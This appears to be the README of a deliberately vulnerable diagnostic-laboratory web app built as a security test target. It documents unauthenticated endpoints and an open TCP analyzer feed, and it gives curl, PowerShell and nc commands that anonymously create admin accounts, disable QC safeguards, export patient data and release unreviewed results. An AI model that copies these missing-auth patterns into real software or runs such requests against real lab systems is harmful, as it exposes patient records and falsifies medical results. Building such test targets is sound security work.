# Diagnostic Lab Workflow

Internal diagnostic laboratory operations system for managing samples, test results, quality-control workflows, and legacy lab-machine integrations.

## Terminology

- **Analyzer / lab machine** — a laboratory instrument that processes physical samples and produces diagnostic measurements (for example a blood analyzer, chemistry analyzer, or PCR machine).
- **Legacy analyzer feed** — an older TCP-based integration channel where lab machines send plain-text messages to the application. It is not an HTTP API and does not pass through the Express/JWT layer.

## Technology Stack

- Node.js 20
- Express 4
- better-sqlite3 (SQLite at `data/lab.db`, created and seeded on first run)
- jsonwebtoken (JWT login)
- Node `net` TCP service (legacy lab-machine feed)

## Setup

```bash
npm install
```

## Run

```bash
npm start
```

Application URL:
- http://localhost:4100 (the server binds to `0.0.0.0`, all interfaces, by default, so the unauthenticated functionality is externally reachable)

The legacy lab-machine feed listens on `tcp://0.0.0.0:9099` (all interfaces); connect locally via `127.0.0.1:9099`.

Optional environment variables: `PORT` (default 4100), `HOST` (default 0.0.0.0), `FEED_PORT` (default 9099), `FEED_HOST` (default 0.0.0.0).

## Seeded Accounts

- lab_administrator
  - username: `amaral`
  - password: `labpass1`
- lab_technician
  - username: `ferreira`
  - password: `labpass2`
- lab_technician
  - username: `costa`
  - password: `labpass3`

## Main Routes

- `GET /health` — service status (public)
- `POST /api/auth/login` — issue a JWT (public)
- `GET /api/samples` — sample worklist (authenticated)
- `GET /api/samples/:id` — sample detail and results (authenticated)
- `POST /api/samples/:id/approve` — reviewer approval for a sample's flagged results (authenticated)
- `POST /api/results/:id/release` — release a sample's results
- `POST /corrections/amend` — amend an already released result
- `POST /integration/analyzer/rerun` — request a sample rerun
- `GET /reports/manifest` — export the sample/result manifest
- `POST /tools/import/invalidate` — invalidate a sample
- `POST /setup/bootstrap-admin` — create a lab account
- `GET /admin/policy` — read QC/approval policy
- `POST /admin/policy/review` — change result-approval policy
- `POST /admin/policy/analyzer-quarantine` — change analyzer-safety policy
- `POST /settings/release-hold` — toggle the automatic result-release hold
- `GET /diagnostics/config` — runtime configuration

Legacy lab-machine feed messages (`tcp://127.0.0.1:9099`):
- `RESULT|<sampleCode>|<resultValue>|release`
- `RERUN|<sampleCode>|<reason>`
- `MANIFEST|TODAY`
- `CANCEL_SAMPLE|<sampleCode>|<reason>`

## Result-Release Policy

Three independent QC safeguards each hold a sample's release for a distinct reason (all seeded enabled):

- **Result-approval** (`POST /admin/policy/review`) — holds samples that have an **abnormal** result (flag other than `normal`) until a reviewer approves them (`POST /api/samples/:id/approve`).
- **Analyzer-quarantine** (`POST /admin/policy/analyzer-quarantine`) — holds samples whose **analyzer is in `maintenance` status**, regardless of result flags.
- **Release-hold** (`POST /settings/release-hold`) — holds samples that have an **amended (corrected)** result until it is re-reviewed (amending a result re-opens its review).

A release is blocked while any active safeguard applies to the sample; the release response lists the specific blocking policies. A sample with only normal results, on an active analyzer, with no amendments releases immediately even with all safeguards enabled (for example seeded sample `S-1005`).

## Frontend Pages

- `/login.html` — sign in
- `/dashboard.html` — sample worklist
- `/sample.html?id=<id>` — sample detail, result release / amend / rerun / invalidate
- `/reports.html` — manifest export
- `/admin.html` — lab accounts, result-approval policy, analyzer-safety policy
- `/settings.html` — automatic result-release hold
- `/diagnostics.html` — runtime configuration

## Critical Functions and Access

### 1) Unauthenticated Web/API Endpoints

The sample read surface (`GET /api/samples`, `GET /api/samples/:id`) is protected by the `requireAuth` middleware ([server.js:35](server.js#L35)). The following critical operations are registered without that middleware and run for anonymous callers:

- `POST /api/results/:id/release` — finalizes a sample's results and makes them visible in the record. Registered without a guard at [server.js:37](server.js#L37); the developer omitted `requireAuth` on this sibling of the protected `/api/samples` group.
- `POST /corrections/amend` — changes an already finalized result. Served by the result-correction router mounted outside the authenticated API boundary at [server.js:39](server.js#L39).
- `POST /integration/analyzer/rerun` — marks a sample to be processed again by a lab machine. Served by the legacy analyzer integration router mounted outside `/api/**` at [server.js:38](server.js#L38).
- `GET /reports/manifest` — downloads consolidated sample/result data (patient name, MRN, results). Reporting route outside the protected API surface at [server.js:40](server.js#L40).
- `POST /tools/import/invalidate` — marks a sample as INVALIDATED. Support/import tooling router with a missing authentication boundary at [server.js:41](server.js#L41).

### 2) Security-Config Authentication Gaps

Routers that change security/QC configuration or create accounts are mounted without `requireAuth`:

- `POST /setup/bootstrap-admin` — creates a lab user with any role (including `lab_administrator`). Forgotten bootstrap/setup route left enabled and anonymous at [server.js:42](server.js#L42).
- `POST /admin/policy/review` — changes the result-approval policy (e.g. removes the second-reviewer requirement). Admin router mounted outside the authenticated group at [server.js:43](server.js#L43).
- `POST /admin/policy/analyzer-quarantine` — disables analyzer quarantine so abnormal results bypass review. Same unguarded admin router ([server.js:43](server.js#L43)).
- `POST /settings/release-hold` — disables the automatic result-release hold so flagged results are finalized without technician review. Settings router with no guard at [server.js:44](server.js#L44).
- `GET /diagnostics/config` — returns internal runtime configuration (environment, internal HTTP/feed bindings, datastore path). Diagnostics router with no guard at [server.js:45](server.js#L45).

### 3) Unauthenticated Network Services and Backend Interfaces

The legacy lab-machine TCP feed ([services/analyzerFeed.js](services/analyzerFeed.js)) accepts plain-text messages with no authentication, shared secret, HMAC, or handshake and immediately executes critical lab operations. The same operations available through the web layer are reachable over the feed by any client that can open the socket.

## Verify Sinks

Tests confirm that unauthenticated callers (no token, no `Authorization` header) can reach each critical function.
Restart the application to reset data after state-changing tests (`npm start`).

Seeded data reference:

| Entity | ID / Code | Notes |
|--------|-----------|-------|
| Sample | id 1 / `S-1001` | Complete Blood Count, abnormal (White Cell Count high), analyzer active |
| Sample | id 2 / `S-1002` | Metabolic Panel, abnormal (Glucose high), analyzer active |
| Sample | id 3 / `S-1003` | PCR Respiratory Panel, normal results, analyzer in maintenance |
| Sample | id 5 / `S-1005` | Thyroid Panel, normal results, analyzer active (releases immediately) |
| Result | id 1 | Hemoglobin, sample 1 |

There is no authentication step — every request below is sent with no credentials.

### Contrast — protected read surface requires authentication

**Linux / macOS:**

```bash
curl -s -o /dev/null -w "%{http_code}\n" http://127.0.0.1:4100/api/samples
```

**Windows (PowerShell):**

```powershell
try { Invoke-WebRequest -Uri "http://127.0.0.1:4100/api/samples" -UseBasicParsing } catch { $_.Exception.Response.StatusCode.value__ }
```

**Expected:** `401` — the read surface enforces authentication, the critical functions below do not.

### 1) Unauthenticated Web/API Endpoints

**Linux / macOS:**

```bash
curl -s -X POST http://127.0.0.1:4100/api/results/5/release
curl -s -X POST -H "Content-Type: application/json" -d '{"resultId":1,"value":"99","flag":"high"}' http://127.0.0.1:4100/corrections/amend
curl -s -X POST -H "Content-Type: application/json" -d '{"sampleId":2,"reason":"qc"}' http://127.0.0.1:4100/integration/analyzer/rerun
curl -s http://127.0.0.1:4100/reports/manifest
curl -s -X POST -H "Content-Type: application/json" -d '{"sampleId":1}' http://127.0.0.1:4100/tools/import/invalidate
```

**Windows (PowerShell):**

```powershell
Invoke-WebRequest -Uri "http://127.0.0.1:4100/api/results/5/release" -Method POST -UseBasicParsing
Invoke-WebRequest -Uri "http://127.0.0.1:4100/corrections/amend" -Method POST -ContentType "application/json" -Body '{"resultId":1,"value":"99","flag":"high"}' -UseBasicParsing
Invoke-WebRequest -Uri "http://127.0.0.1:4100/integration/analyzer/rerun" -Method POST -ContentType "application/json" -Body '{"sampleId":2,"reason":"qc"}' -UseBasicParsing
Invoke-WebRequest -Uri "http://127.0.0.1:4100/reports/manifest" -UseBasicParsing
Invoke-WebRequest -Uri "http://127.0.0.1:4100/tools/import/invalidate" -Method POST -ContentType "application/json" -Body '{"sampleId":1}' -UseBasicParsing
```

**Expected:** Each returns `200` with a success body (`released`, `amended`, `queued`, manifest entries, `invalidated`) with no credentials supplied. Sample 5 has only normal results on an active analyzer, so it releases while QC policy is active; a sample held by a QC safeguard (such as 1, abnormal) returns `409` with the blocking policies listed, until the Category 2 policy safeguards are disabled (see the policy-bypass note below).

### 2) Security-Config Authentication Gaps

**Linux / macOS:**

```bash
curl -s -X POST -H "Content-Type: application/json" -d '{"username":"intruder","password":"x","fullName":"Anon","role":"lab_administrator"}' http://127.0.0.1:4100/setup/bootstrap-admin
curl -s -X POST -H "Content-Type: application/json" -d '{"secondReviewerRequired":false}' http://127.0.0.1:4100/admin/policy/review
curl -s -X POST -H "Content-Type: application/json" -d '{"quarantineEnabled":false}' http://127.0.0.1:4100/admin/policy/analyzer-quarantine
curl -s -X POST -H "Content-Type: application/json" -d '{"releaseHoldEnabled":false}' http://127.0.0.1:4100/settings/release-hold
curl -s http://127.0.0.1:4100/diagnostics/config
```

**Windows (PowerShell):**

```powershell
Invoke-WebRequest -Uri "http://127.0.0.1:4100/setup/bootstrap-admin" -Method POST -ContentType "application/json" -Body '{"username":"intruder","password":"x","fullName":"Anon","role":"lab_administrator"}' -UseBasicParsing
Invoke-WebRequest -Uri "http://127.0.0.1:4100/admin/policy/review" -Method POST -ContentType "application/json" -Body '{"secondReviewerRequired":false}' -UseBasicParsing
Invoke-WebRequest -Uri "http://127.0.0.1:4100/admin/policy/analyzer-quarantine" -Method POST -ContentType "application/json" -Body '{"quarantineEnabled":false}' -UseBasicParsing
Invoke-WebRequest -Uri "http://127.0.0.1:4100/settings/release-hold" -Method POST -ContentType "application/json" -Body '{"releaseHoldEnabled":false}' -UseBasicParsing
Invoke-WebRequest -Uri "http://127.0.0.1:4100/diagnostics/config" -UseBasicParsing
```

**Expected:** A new `lab_administrator` account is created; the approval, quarantine, and release-hold policies are changed; and `/diagnostics/config` returns internal runtime configuration (environment, internal service bindings, datastore path) — all without authentication.

Policy bypass (chains the policy sinks above into a result release without review):

**Linux / macOS:**

```bash
curl -s -X POST http://127.0.0.1:4100/api/results/1/release
```

**Windows (PowerShell):**

```powershell
Invoke-WebRequest -Uri "http://127.0.0.1:4100/api/results/1/release" -Method POST -UseBasicParsing
```

**Expected:** Before disabling the policies, releasing flagged sample 1 returns `409` (held for review). After the three policy safeguards are disabled anonymously above, the same call returns `200` and the flagged results are released without any reviewer approval.

### 3) Unauthenticated Network Services and Backend Interfaces

The legacy lab-machine feed accepts plain-text messages on `tcp://127.0.0.1:9099` with no authentication.

**Linux / macOS:**

```bash
printf 'RESULT|S-1005|2.1|release\n'        | nc 127.0.0.1 9099
printf 'RERUN|S-1002|reanalyze\n'          | nc 127.0.0.1 9099
printf 'MANIFEST|TODAY\n'                  | nc 127.0.0.1 9099
printf 'CANCEL_SAMPLE|S-1001|contaminated\n' | nc 127.0.0.1 9099
```

**Windows (PowerShell):**

```powershell
function Send-Feed($msg) {
  $c = New-Object System.Net.Sockets.TcpClient("127.0.0.1", 9099)
  $s = $c.GetStream(); $w = New-Object System.IO.StreamWriter($s); $r = New-Object System.IO.StreamReader($s)
  $w.WriteLine($msg); $w.Flush(); Start-Sleep -Milliseconds 150; $r.ReadLine(); $c.Close()
}
Send-Feed "RESULT|S-1005|2.1|release"
Send-Feed "RERUN|S-1002|reanalyze"
Send-Feed "MANIFEST|TODAY"
Send-Feed "CANCEL_SAMPLE|S-1001|contaminated"
```

**Expected:** The feed replies `OK released S-1005`, `OK rerun-queued S-1002`, `OK manifest [...]`, and `OK discarded S-1001` — releasing results, queuing a rerun, exporting the manifest, and discarding a sample with no caller authentication. (S-1005 has only normal results on an active analyzer, so it releases under active QC policy; a sample held by a QC safeguard returns `HELD ... pending-review` until the safeguards are disabled.)

## Technician Flows

- lab_technician: sign in, review the worklist, open a sample, release / amend / rerun / invalidate results, export the manifest.
- lab_administrator: all technician flows plus managing lab accounts, result-approval and analyzer-safety policy, the automatic result-release hold, and viewing runtime diagnostics.
